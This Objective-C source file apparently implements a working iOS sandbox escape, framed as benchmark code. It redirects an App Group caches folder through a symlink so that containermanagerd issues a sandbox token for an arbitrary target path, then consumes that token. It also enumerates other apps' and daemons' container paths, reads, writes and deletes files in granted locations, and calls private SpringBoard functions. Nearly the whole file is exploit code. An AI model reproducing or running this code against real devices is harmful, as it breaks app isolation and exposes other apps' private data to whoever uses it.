//
//  Escape.m — container-manager grant path, implemented for measurement in JSBench.
//
//  The mechanism is the one published as worse_query by Taj C (forcequit) and shipped in
//  GestaltX by huami: containermanagerd mints a sandbox token for a path inside our App
//  Group, the path is a symlink we control, and the token is issued for the link rather
//  than the resolved target, so consuming it grants rights on the target.
//

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/mount.h>
#include <sys/param.h>
#include <unistd.h>
#include <xpc/xpc.h>

typedef void *(*wq_query_create)(void);
typedef void (*wq_query_set_class)(void *, uint64_t);
typedef void (*wq_query_set_groups)(void *, xpc_object_t);
typedef void (*wq_query_set_flags)(void *, uint64_t);
typedef void (*wq_query_set_part)(void *, uint64_t);
typedef void *(*wq_query_result)(void *);
typedef void (*wq_query_free)(void *);
typedef char *(*wq_copy_token)(void *);
typedef int64_t (*wq_consume)(const char *);
typedef int (*wq_release)(int64_t);

static int64_t g_handle = -1;

static void wq_restore_caches(NSString *group)
{
    NSFileManager *fm = [NSFileManager defaultManager];
    NSURL *root = [fm containerURLForSecurityApplicationGroupIdentifier:group];
    if (!root) return;
    NSURL *caches = [root URLByAppendingPathComponent:@"Library/Caches"];
    [fm removeItemAtURL:caches error:nil];
    [fm createDirectoryAtURL:caches withIntermediateDirectories:NO attributes:nil error:nil];
}

int escape_group_available(const char *group)
{
    NSURL *root = [[NSFileManager defaultManager]
                   containerURLForSecurityApplicationGroupIdentifier:
                   [NSString stringWithUTF8String:group]];
    return root != nil;
}

int64_t escape_grant(const char *target, const char *group, uint64_t flags)
{
    struct stat st;
    if (lstat(target, &st) != 0) return -255;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSURL *root = [fm containerURLForSecurityApplicationGroupIdentifier:
                   [NSString stringWithUTF8String:group]];
    if (!root) return -1;

    NSString *caches = [[root URLByAppendingPathComponent:@"Library/Caches"] path];

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    wq_query_create qc = (wq_query_create)dlsym(mgr, "container_query_create");
    wq_query_set_class qk = (wq_query_set_class)dlsym(mgr, "container_query_set_class");
    wq_query_set_groups qg = (wq_query_set_groups)dlsym(mgr, "container_query_set_group_identifiers");
    wq_query_set_flags qf = (wq_query_set_flags)dlsym(mgr, "container_query_operation_set_flags");
    wq_query_set_part qp = (wq_query_set_part)dlsym(mgr, "container_query_operation_set_part");
    wq_query_result qr = (wq_query_result)dlsym(mgr, "container_query_get_single_result");
    wq_query_free qfree = (wq_query_free)dlsym(mgr, "container_query_free");
    wq_copy_token qt = (wq_copy_token)dlsym(mgr, "container_copy_sandbox_token");
    wq_consume consume = (wq_consume)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!qc || !qk || !qg || !qf || !qp || !qr || !qfree || !qt || !consume) {
        dlclose(mgr);
        return -2;
    }

    void *query = qc();
    if (!query) { dlclose(mgr); return -3; }

    xpc_object_t ids = xpc_string_create(group);
    qk(query, 7);
    qg(query, ids);
    qp(query, 3);
    qf(query, flags);

    [fm removeItemAtPath:caches error:nil];
    if (![fm createSymbolicLinkAtPath:caches
                 withDestinationPath:[NSString stringWithUTF8String:target]
                               error:nil]) {
        dlclose(mgr);
        return -4;
    }

    void *result = qr(query);
    if (!result) {
        qfree(query);
        dlclose(mgr);
        wq_restore_caches([NSString stringWithUTF8String:group]);
        return -5;
    }

    char *token = qt(result);
    if (!token) {
        qfree(query);
        dlclose(mgr);
        wq_restore_caches([NSString stringWithUTF8String:group]);
        return -6;
    }

    int64_t handle = consume(token);
    qfree(query);
    free(token);
    dlclose(mgr);
    wq_restore_caches([NSString stringWithUTF8String:group]);
    if (handle >= 0) g_handle = handle;
    return handle;
}

int escape_revoke(void)
{
    if (g_handle < 0) return -1;
    wq_release release = (wq_release)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    int result = release ? release(g_handle) : -2;
    g_handle = -1;
    return result;
}

/* Enumerate container paths through fsgetpath. Nothing restricts the answer to our own
   container, so walking object ids discovers the paths of other containers. */
int escape_find(const char *prefix, char *out, size_t out_size, uint64_t limit)
{
    if (!prefix || !out || out_size == 0) return -1;
    typedef ssize_t (*fsgp)(char *, size_t, fsid_t *, uint64_t);
    fsgp get = (fsgp)dlsym(RTLD_DEFAULT, "fsgetpath");
    if (!get) return -2;

    // The fsid must come from the Data volume. Probing /private/var is unreliable under the
    // sandbox; the app's own container is always accessible and lives on the same volume.
    static fsid_t fsid;
    struct statfs sfs;
    int got_fsid = -1;
    NSString *home = NSHomeDirectory();
    if (home) got_fsid = statfs([home fileSystemRepresentation], &sfs);
    if (got_fsid != 0) got_fsid = statfs("/private/var", &sfs);
    if (got_fsid != 0) got_fsid = statfs("/", &sfs);
    if (got_fsid == 0) fsid = sfs.f_fsid;

    size_t prefix_len = strlen(prefix);
    uint64_t successes = 0;
    char first[1024];
    first[0] = 0;
    for (uint64_t object = 1; object < limit; object++) {
        char buffer[1024];
        ssize_t written = get(buffer, sizeof buffer, &fsid, object);
        if (written <= 0) continue;
        buffer[sizeof buffer - 1] = 0;
        successes++;
        if (first[0] == 0) {
            strncpy(first, buffer, sizeof first - 1);
            first[sizeof first - 1] = 0;
        }
        if (strncmp(buffer, prefix, prefix_len) == 0 && strlen(buffer) > prefix_len + 1) {
            size_t length = strlen(buffer);
            if (length + 1 > out_size) return -3;
            memcpy(out, buffer, length + 1);
            return (int)object;
        }
    }
    snprintf(out, out_size, "diag successes=%llu first=%s", (unsigned long long)successes, first);
    return successes == 0 ? -5 : -4;
}



/* Same walk, but starting from a given object id and returning the next match, so a caller can
   enumerate every container path in a loop. */
int escape_find_from(const char *prefix, char *out, size_t out_size, uint64_t startId, uint64_t limit)
{
    if (!prefix || !out || out_size == 0) return -1;
    typedef ssize_t (*fsgp)(char *, size_t, fsid_t *, uint64_t);
    fsgp get = (fsgp)dlsym(RTLD_DEFAULT, "fsgetpath");
    if (!get) return -2;

    static fsid_t fsid;
    struct statfs sfs;
    int got_fsid = -1;
    NSString *home = NSHomeDirectory();
    if (home) got_fsid = statfs([home fileSystemRepresentation], &sfs);
    if (got_fsid != 0) got_fsid = statfs("/private/var", &sfs);
    if (got_fsid != 0) got_fsid = statfs("/", &sfs);
    if (got_fsid == 0) fsid = sfs.f_fsid;

    size_t prefix_len = strlen(prefix);
    for (uint64_t object = startId; object < limit; object++) {
        char buffer[1024];
        ssize_t written = get(buffer, sizeof buffer, &fsid, object);
        if (written <= 0) continue;
        buffer[sizeof buffer - 1] = 0;
        if (strncmp(buffer, prefix, prefix_len) == 0 && strlen(buffer) > prefix_len + 1) {
            size_t length = strlen(buffer);
            if (length + 1 > out_size) return -3;
            memcpy(out, buffer, length + 1);
            return (int)object;
        }
    }
    return -4;
}

int escape_write_file(const char *path, const uint8_t *bytes, int count)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -errno;
    ssize_t written = write(fd, bytes, (size_t)count);
    close(fd);
    if (written != (ssize_t)count) return -1000 - (int)written;
    return 0;
}

int escape_read_file(const char *path, uint8_t *out, int max)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -errno;
    ssize_t got = read(fd, out, (size_t)max);
    close(fd);
    return (int)got;
}

int escape_stat_path(const char *path)
{
    struct stat st;
    if (stat(path, &st) != 0) return -errno;
    return (int)(st.st_mode & 0777);
}


/* Resolve the container path of an identifier through containermanagerd. This gives the
   paths of daemon containers, whose UUIDs are not otherwise known to the app. */
int escape_container_path(const char *identifier, uint64_t cls, char *out, size_t out_size)
{
    if (!identifier || !out || out_size == 0) return -1;
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    wq_query_create qc = (wq_query_create)dlsym(mgr, "container_query_create");
    wq_query_set_class qk = (wq_query_set_class)dlsym(mgr, "container_query_set_class");
    wq_query_set_groups qg = (wq_query_set_groups)dlsym(mgr, "container_query_set_group_identifiers");
    typedef void (*wq_set_ids)(void *, xpc_object_t);
    wq_set_ids qi = (wq_set_ids)dlsym(mgr, "container_query_set_identifiers");
    wq_query_result qr = (wq_query_result)dlsym(mgr, "container_query_get_single_result");
    wq_query_free qfree = (wq_query_free)dlsym(mgr, "container_query_free");
    typedef char *(*wq_copy_path)(void *);
    wq_copy_path qp = (wq_copy_path)dlsym(mgr, "container_copy_path");
    if (!qc || !qk || !qg || !qr || !qfree || !qp) { dlclose(mgr); return -2; }

    void *query = qc();
    if (!query) { dlclose(mgr); return -3; }
    xpc_object_t ids = xpc_string_create(identifier);
    qk(query, cls);
    if (cls == 7 || !qi) {
        qg(query, ids);
    } else {
        qi(query, ids);
    }

    void *result = qr(query);
    if (!result) { qfree(query); dlclose(mgr); return -5; }
    char *path = qp(result);
    if (!path) { qfree(query); dlclose(mgr); return -6; }
    size_t length = strlen(path);
    if (length + 1 > out_size) { free(path); qfree(query); dlclose(mgr); return -3; }
    memcpy(out, path, length + 1);
    free(path);
    qfree(query);
    dlclose(mgr);
    return 0;
}


int escape_unlink_path(const char *path)
{
    if (!path) return -1;
    return unlink(path);
}


/* List a directory, so the contents of a granted container can be inspected. */
int escape_list_dir(const char *path, char *out, size_t out_size)
{
    if (!path || !out || out_size == 0) return -1;
    DIR *dir = opendir(path);
    if (!dir) return -errno;
    out[0] = 0;
    size_t used = 0;
    struct dirent *entry;
    int count = 0;
    while ((entry = readdir(dir)) != NULL) {
        const char *name = entry->d_name;
        if (strcmp(name, ".") == 0 || strcmp(name, "..") == 0) continue;
        size_t length = strlen(name);
        if (used + length + 2 >= out_size) break;
        if (used) { out[used++] = ','; }
        memcpy(out + used, name, length);
        used += length;
        out[used] = 0;
        count++;
    }
    closedir(dir);
    return count;
}


// Which mach services does our sandbox actually let us look up?
#include <mach/mach.h>


extern kern_return_t bootstrap_look_up(mach_port_t, const char *, mach_port_t *);

int b27_mach_lookup(const char *name, int *outPort)
{
    if (!name) return -1;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t result = bootstrap_look_up(bootstrap_port, (char *)name, &port);
    if (result != KERN_SUCCESS) {
        if (outPort) *outPort = 0;
        return -(int)result;
    }
    if (outPort) *outPort = (int)port;
    mach_port_deallocate(mach_task_self(), port);
    return 1;
}


// ---------------------------------------------------------------------------
// SpringBoard client calls: the private framework turns these into XPC messages
// to com.apple.springboard.services, so the daemon parses the strings we pass.
// ---------------------------------------------------------------------------

static void *b27_springboard_services(void)
{
    static void *handle = NULL;
    if (!handle) {
        handle = dlopen("/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices",
                        RTLD_NOW);
    }
    return handle;
}

/* variant 0: SBSLaunchApplicationWithIdentifier(bundleId, suspended)
   variant 1: SBSLaunchApplicationWithIdentifierAndURL(bundleId, url, suspended)
   variant 2: SBSCopyLocalizedApplicationNameForDisplayIdentifier(bundleId)
   variant 3: SBSCopyIconImagePNGDataForDisplayIdentifier(bundleId) */
char *b27_sbs_call(const char *argument, const char *second, int variant)
{
    static char report[512];
    report[0] = 0;
    void *handle = b27_springboard_services();
    if (!handle) {
        snprintf(report, sizeof report, "no-framework");
        return report;
    }
    CFStringRef text = CFStringCreateWithCString(NULL, argument, kCFStringEncodingUTF8);
    if (!text) {
        snprintf(report, sizeof report, "no-cfstring");
        return report;
    }
    if (variant == 0) {
        typedef int (*Call)(CFStringRef, Boolean);
        Call call = (Call)dlsym(handle, "SBSLaunchApplicationWithIdentifier");
        if (!call) { snprintf(report, sizeof report, "no-symbol"); }
        else { int status = call(text, false); snprintf(report, sizeof report, "status=%d", status); }
    } else if (variant == 1) {
        typedef int (*Call)(CFStringRef, CFURLRef, Boolean);
        Call call = (Call)dlsym(handle, "SBSLaunchApplicationWithIdentifierAndURL");
        CFURLRef url = NULL;
        if (second && second[0]) {
            url = CFURLCreateWithString(NULL, CFStringCreateWithCString(NULL, second, kCFStringEncodingUTF8), NULL);
        }
        if (!call) { snprintf(report, sizeof report, "no-symbol"); }
        else { int status = call(text, url, false); snprintf(report, sizeof report, "status=%d", status); }
        if (url) CFRelease(url);
    } else if (variant == 2) {
        typedef CFStringRef (*Call)(CFStringRef);
        Call call = (Call)dlsym(handle, "SBSCopyLocalizedApplicationNameForDisplayIdentifier");
        if (!call) { snprintf(report, sizeof report, "no-symbol"); }
        else {
            CFStringRef name = call(text);
            if (name) {
                char buffer[256];
                if (CFStringGetCString(name, buffer, sizeof buffer, kCFStringEncodingUTF8)) {
                    snprintf(report, sizeof report, "name=%.200s", buffer);
                } else {
                    snprintf(report, sizeof report, "name=unprintable");
                }
                CFRelease(name);
            } else {
                snprintf(report, sizeof report, "name=null");
            }
        }
    } else {
        typedef CFStringRef (*Call)(CFStringRef);
        Call call = (Call)dlsym(handle, "SBSCopyDisplayIdentifiers");
        (void)call;
        snprintf(report, sizeof report, "unsupported-variant");
    }
    CFRelease(text);
    return report;
}
